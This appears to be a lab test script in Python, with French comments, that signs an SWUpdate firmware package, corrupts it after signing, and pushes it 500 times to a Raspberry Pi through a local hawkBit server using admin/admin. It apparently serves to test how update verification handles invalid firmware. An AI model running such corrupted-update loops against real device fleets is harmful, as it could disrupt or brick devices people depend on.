import os
import random
import time
import requests
import subprocess
import tempfile
import hashlib
import re
from requests.auth import HTTPBasicAuth

BASE_URL = "http://localhost:8080"
AUTH = HTTPBasicAuth("admin", "admin")
HEADERS = {"Content-Type": "application/json", "Accept": "application/json"}

# Utilisation d'une session HTTP persistante
SESSION = requests.Session()
SESSION.auth = AUTH
SESSION.headers.update(HEADERS)


def swap_bit_blocks(filepath, block_size_bytes=4, offset_start=9400000):
    """Corrompt l'archive .swu pour simuler un firmware invalide à la vérification."""
    file_size = os.path.getsize(filepath)
    if offset_start % block_size_bytes != 0:
        aligned_start = ((offset_start // block_size_bytes) + 1) * block_size_bytes
    else:
        aligned_start = offset_start
    
    usable_size = file_size - aligned_start
    if usable_size < 2 * block_size_bytes:
        raise ValueError(f"Fichier trop court pour l'offset donné.")
    
    num_blocks = usable_size // block_size_bytes
    idx1, idx2 = random.sample(range(num_blocks), 2)
    pos1 = aligned_start + (idx1 * block_size_bytes)
    pos2 = aligned_start + (idx2 * block_size_bytes)
    
    with open(filepath, "r+b") as f:
        f.seek(pos1)
        data1 = f.read(block_size_bytes)
        f.seek(pos2)
        data2 = f.read(block_size_bytes)
        f.seek(pos1)
        f.write(data2)
        f.seek(pos2)
        f.write(data1)
    return pos1, pos2


def generate_single_swu(clean_filepath, output_filepath, private_key_path, cert_path, unique_id):
    """Génère un unique .swu correctement formaté, signé, puis applique le vecteur d'attaque."""
    print(f"[*] Génération du fichier unique .swu signé et corrompu...")
    with tempfile.TemporaryDirectory() as tmpdir:
        with open(clean_filepath, 'rb') as f_in:
            subprocess.run(["cpio", "-id", "--quiet"], stdin=f_in, cwd=tmpdir, check=True)
        
        kernel_path = os.path.join(tmpdir, "kernel8.img")
        sw_desc_path = os.path.join(tmpdir, "sw-description")
        
        sha256_hash = hashlib.sha256()
        with open(kernel_path, "rb") as f:
            for byte_block in iter(lambda: f.read(4096), b""):
                sha256_hash.update(byte_block)
        real_kernel_hash = sha256_hash.hexdigest()
        
        with open(sw_desc_path, "r") as f:
            sw_desc_content = f.read()
        
        updated_content = re.sub(
            r'sha256\s*=\s*"[a-fA-F0-9]{64}"',
            f'sha256 = "{real_kernel_hash}"',
            sw_desc_content
        )
        updated_content += f"\n/* Update ID: {unique_id} */\n"
        
        with open(sw_desc_path, "w") as f:
            f.write(updated_content)
            
        sig_path = os.path.join(tmpdir, "sw-description.sig")
        subprocess.run([
            "openssl", "cms", "-sign", "-in", sw_desc_path, "-out", sig_path,
            "-signer", cert_path, "-inkey", private_key_path, "-outform", "DER",
            "-nosmimecap", "-binary"
        ], check=True)
        
        files = ["sw-description", "sw-description.sig"]
        for f in os.listdir(tmpdir):
            if f not in files:
                files.append(f)
        files_list_str = "\n".join(files) + "\n"
        
        with open(output_filepath, 'wb') as f_out:
            subprocess.run(
                ["cpio", "-ov", "-H", "crc", "--quiet"],
                input=files_list_str.encode('utf-8'),
                stdout=f_out, cwd=tmpdir, check=True
            )
            
        swap_bit_blocks(output_filepath, 4, 9400000)
    print("[*] Fichier unique prêt à l'emploi !\n")


def create_kernel_distribution_set(module_id, version, name):
    url = f"{BASE_URL}/rest/v1/distributionsets"
    payload = [{
        "name": name,
        "version": version,
        "description": "Mise à jour du noyau Linux",
        "type": "os",
        "modules": [{"id": module_id}]
    }]
    response = SESSION.post(url, json=payload, timeout=5)
    response.raise_for_status()
    return response.json()[0]["id"]


def create_software_module(name, version, module_type="os"):
    url = f"{BASE_URL}/rest/v1/softwaremodules"
    payload = [{
        "name": name,
        "version": version,
        "type": module_type,
        "description": "Module de mise à jour"
    }]
    response = SESSION.post(url, json=payload, timeout=5)
    response.raise_for_status()
    return response.json()[0]["id"]


def upload_artifact(module_id, filepath):
    url = f"{BASE_URL}/rest/v1/softwaremodules/{module_id}/artifacts"
    filename = os.path.basename(filepath)
    with open(filepath, "rb") as f:
        files = {"file": (filename, f, "application/octet-stream")}
        
        # Surcharge temporaire du Content-Type pour éviter l'erreur 415
        headers = {"Accept": "application/json"}
        if "Content-Type" in SESSION.headers:
            del SESSION.headers["Content-Type"]
            
        try:
            response = SESSION.post(url, files=files, headers=headers, timeout=60)
            response.raise_for_status()
        finally:
            SESSION.headers["Content-Type"] = "application/json"


def cancel_active_actions(controller_id):
    url = f"{BASE_URL}/rest/v1/targets/{controller_id}/actions"
    try:
        res = SESSION.get(url, timeout=2)
        if res.status_code == 200:
            actions = res.json().get("content", [])
            for action in actions:
                action_id = action.get("id")
                status = action.get("status", "")
                if status not in ["FINISHED", "CANCELED"]:
                    cancel_url = f"{BASE_URL}/rest/v1/targets/{controller_id}/actions/{action_id}"
                    SESSION.delete(cancel_url, timeout=2)
    except Exception:
        pass


def clear_target_assignment(controller_id):
    cancel_active_actions(controller_id)
    url = f"{BASE_URL}/rest/v1/targets/{controller_id}/assignedDS"
    try:
        SESSION.delete(url, timeout=3)
        time.sleep(0.1)  # Petite pause de stabilisation du détachement
    except requests.exceptions.RequestException:
        pass


def assign_target_directly(controller_id, distribution_set_id):
    clear_target_assignment(controller_id)
    url = f"{BASE_URL}/rest/v1/targets/{controller_id}/assignedDS"
    payload = [{"id": distribution_set_id}]
    response = SESSION.post(url, json=payload, timeout=3)
    response.raise_for_status()
    time.sleep(0.1)  # Petite pause après l'assignation


def delete_hawkbit_resource(resource_type, resource_id):
    url = f"{BASE_URL}/rest/v1/{resource_type}/{resource_id}"
    try:
        SESSION.delete(url, timeout=3)
    except requests.exceptions.RequestException:
        pass


def wait_for_target_completion(controller_id, last_action_id=0):
    actions_url = f"{BASE_URL}/rest/v1/targets/{controller_id}/actions?sort=id:DESC&limit=1"
    while True:
        try:
            res = SESSION.get(actions_url, timeout=2)
            res.raise_for_status()
            data = res.json()
            if not data or "content" not in data or len(data["content"]) == 0:
                time.sleep(0.1)
                continue
            
            latest_action = data["content"][0]
            action_id = latest_action.get("id")
            status = latest_action.get("status", "").upper()
            
            if action_id <= last_action_id:
                time.sleep(0.1)
                continue
                
            if status in ["FINISHED", "ERROR", "CANCELED"]:
                return status, action_id
            
            time.sleep(0.1)
        except requests.exceptions.RequestException:
            time.sleep(0.1)


def run_deployment_loop(controller_id, working_filename, total_cycles=50):
    last_action = 0
    prev_dist_id = None
    prev_mod_id = None
    
    for cycle in range(1, total_cycles + 1):
        print(f"\n{'='*20} CYCLE #{cycle}/{total_cycles} {'='*20}")
        try:
            unique_id = int(time.time() * 1000)
            module_name = f"Attaque_Module_{unique_id}"
            module_version = f"1.0.{cycle}"
            dist_name = f"Update_Corrompue_{unique_id}"
            
            # 1. Nettoyage de l'ancien cycle
            if prev_dist_id or prev_mod_id:
                clear_target_assignment(controller_id)
                if prev_dist_id:
                    delete_hawkbit_resource("distributionsets", prev_dist_id)
                if prev_mod_id:
                    delete_hawkbit_resource("softwaremodules", prev_mod_id)
                prev_dist_id = None
                prev_mod_id = None
                time.sleep(0.1)  # Respiration serveur entre les suppressions et créations
            
            # 2. Création des nouvelles ressources
            mod_id = create_software_module(module_name, module_version)
            upload_artifact(mod_id, working_filename)
            dist_id = create_kernel_distribution_set(mod_id, module_version, dist_name)
            
            # 3. Assignation
            assign_target_directly(controller_id, dist_id)
            
            prev_dist_id = dist_id
            prev_mod_id = mod_id
            
            # 4. Surveillance
            result, last_action = wait_for_target_completion(controller_id, last_action)
            print(f"[*] Action #{last_action} terminée : {result}")
            
            # Petite pause de transition entre les cycles
            time.sleep(0.1)
            
        except Exception as err:
            print(f"[-] Erreur cycle #{cycle} : {err}")
            clear_target_assignment(controller_id)
            if 'dist_id' in locals() and dist_id:
                delete_hawkbit_resource("distributionsets", dist_id)
            if 'mod_id' in locals() and mod_id:
                delete_hawkbit_resource("softwaremodules", mod_id)
            time.sleep(0.5)


def main():
    clean_file = "update_clean.swu"
    working_file = "update_working.swu"
    private_key = "swupdate-priv.pem"
    cert_file = "swupdate-cert.pem"
    target_id = "rpi-01"
    
    if not os.path.exists(clean_file) or not os.path.exists(private_key) or not os.path.exists(cert_file):
        print("[Erreur] Fichiers requis manquants.")
        return
        
    base_timestamp = int(time.time() * 1000)
    generate_single_swu(clean_file, working_file, private_key, cert_file, base_timestamp)
    
    run_deployment_loop(target_id, working_file, total_cycles=500)


if __name__ == "__main__":
    main()